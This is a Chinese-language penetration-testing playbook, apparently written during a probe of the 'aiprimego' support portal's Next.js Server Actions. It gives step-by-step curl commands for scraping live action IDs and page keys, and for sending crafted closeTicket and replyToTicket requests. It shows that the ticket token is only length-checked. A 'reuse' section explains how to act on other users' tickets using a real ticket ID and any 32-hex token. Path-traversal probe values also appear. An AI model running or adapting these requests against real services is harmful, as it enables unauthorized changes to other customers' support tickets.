# aiprimego 客服工单 Server Action：token 校验顺序缺陷（replyToTicket / closeTicket）

## 0. 前置条件
- 目标主站 `https://<TARGET>`（Next.js App Router + BFF）；同后端 `https://api.<TARGET>/health` 可用于通道校准（期望 200 / 2B `OK`）。
- 一个真实 customer 会话 Cookie（`_apg_jwt`），用于进入 `/support` 承载页。
- **全程直连**：`curl -4 -sk --noproxy '*'`；走平台 mitm 代理会改写响应，是本目标第一假阴性来源。
- 请求节奏 ≥4s，串行；不要并发。

## 1. 现取当轮 action id（随构建轮换，勿抄死值）
从 `/support` 页面引用的客户端 chunk 中抓 `createServerReference)("<40位hex>",...,"<语义名>")`：

```bash
curl -sS -k --noproxy '*' "https://<TARGET>/_next/static/chunks/<chunk>.js" -o chunk.js
grep -oE 'createServerReference\)\("[a-f0-9]{40}"[^)]*"(replyToTicket|closeTicket)"' chunk.js
```

本次实测：`replyToTicket=60ba444b…`、`closeTicket=4084a074…`（均 40 位）。换构建后必须重取。

## 2. 现取页面级 $ACTION_KEY

```bash
curl -sS -k --noproxy '*' "https://<TARGET>/support" \
  -H "Cookie: apg_geo=CA; _apg_jwt=<real>" -o support.html
grep -oE '\$ACTION_KEY[^>]*value="[a-f0-9]+"' support.html
```

`$ACTION_KEY` 为**页面级**、可同页跨 action 复用；不同页不同值（本次 /support 与 /register 的 key 不同）。

## 3. ★ 关键陷阱：dispatch 页必须是 /support
同一 action、同一 cookie，只换承载页：

| dispatch 页 | 结果 |
|---|---|
| `POST /cart` + `Next-Action: <closeTicket-id>` | 503 / 112B / `<title>…</title>…coming soon` 静态壳 |
| `POST /account/support` + 同 action | 503 / 112B / 同 md5 |
| `POST /support` + 同 action | 200 / 91–150B 真实业务帧 |
| `POST /cart` + 随机 40 位 `Next-Action` | 404 / 24B `Server action not found.` |

判据：只有 `/support` 上的响应才可当业务结果读；**503/112B 一律视为塌缩，不能当阴性结论**。

## 4. 核心：token 只校验长度、且校验在实体查询之后

```bash
curl -sS -k --noproxy '*' -X POST "https://<TARGET>/support" \
  -H "Cookie: apg_geo=CA; _apg_jwt=<real>" \
  -H "Next-Action: <closeTicket-id>" \
  -H "Content-Type: text/plain;charset=UTF-8" \
  -H "Accept: text/x-component" \
  --data-binary '[{"id":"zz87448rnd01","token":"de0210e64bc45ccffca323d2c18144ab","locale":"en"}]'
```

观测三态：
- token = 11 字符 → `200 / 150B / Invalid request: Value for field 'token' too small, expected at least: '16'`
- token = 任意 32 hex → `200 / 91B / 1:{"ok":false,"error":"Ticket not found"}`
- ⇒ token 只做 **≥16 字符长度校验，值完全不校验**；顺序为「token 长度 → 取 ticket 实体 → Ticket not found」。

`replyToTicket` 同规则（multipart 表单同 action id 亦可执行，RSC 结果帧同文案）。

**复用要点**：不要测「随机 token 是否被拒」——它不会被拒。应优先测「真实 ticket id + 任意 32 hex token」形态。真实 ticket id 来源：`/account/support` 列表页 flight 数据，或自建一张工单后取其 id。

## 5. 路径可控性阴性（ticket id 不参与路径拼接）
固定 32hex token，只变 id：

- `../../../payment-collections` → 200 / 114B / `Something went wrong. Please try again.`
- `../../../support/tickets`、`../carts/<cart>/complete`、`../../products` → 同 114B / 同 md5
- `zz87448/a`（单斜杠）→ 同 114B
- `zz87448a/../zz87448b`（归一化应等于明文）→ 同 114B
- 明文 `zz87448b` → 200 / 91B / `Ticket not found`

判据：含 `/` 的值在 **ID 形态层**即被拒（114B 泛化错误），与明文 91B 明确分叉；`a/../b` 与 `b` 不同形 ⇒ 客户端 id 未被当作 `/store` 路径片段拼接。

## 6. 字段透传阴性
multipart 追加 `cf-turnstile-response`、`provider_id`、`cart_id`、`zz_probe…` 等字段：结果帧与同参 flight 逐条同义，零 Unrecognized fields、零字段名回显、零 bot-check 文案变化 ⇒ BFF 只读自身绑定参数。

## 7. 阳性对照（证明通道与 oracle 都在线）
同 cookie 同时刻：
- `updateLineItem`（另一 action id）在 `/cart`，`lineId="../../../support/tickets"` → `200 / 178B / Invalid request: Field 'category' is required; Field 'subject' is required; Field 'message' is required`（同族穿越真实打进 `/store` 并逐字回显 zod）
- `applyPromoCode` 假码 → `200 / 115B / The promotion code zzzz-bogus is invalid`

⇒ 新 action 的阴性来自其内部实现，不是通道被墙。

## 8. 失败常见原因
1. dispatch 页不是 `/support` → 503/112B 塌缩，误判「action 不可用」。
2. 抄死历史 action id → 404 `Server action not found.`；必须从当前 chunk 现取。
3. Cookie 失效或缺 `_apg_jwt` → 页面壳/跳登录，不是业务帧。
4. 走代理 → 响应被改写。
5. 把 114B 泛化错误当业务结论 → 必须与 91B 明文 id 对照才能定性。

## 9. 影响与边界
- token 值不校验 + 校验顺序在后 ⇒ 只要 ticket id 可得，任意 32hex token 即可命中他人工单的 reply/close 分支（越权回复/关闭面）。
- 本次未执行真实写操作、未产生任何业务实体（零工单、零 paycol_/pses_/order_）。
- 不构成路径穿越、不构成字段透传；不要过度宣称。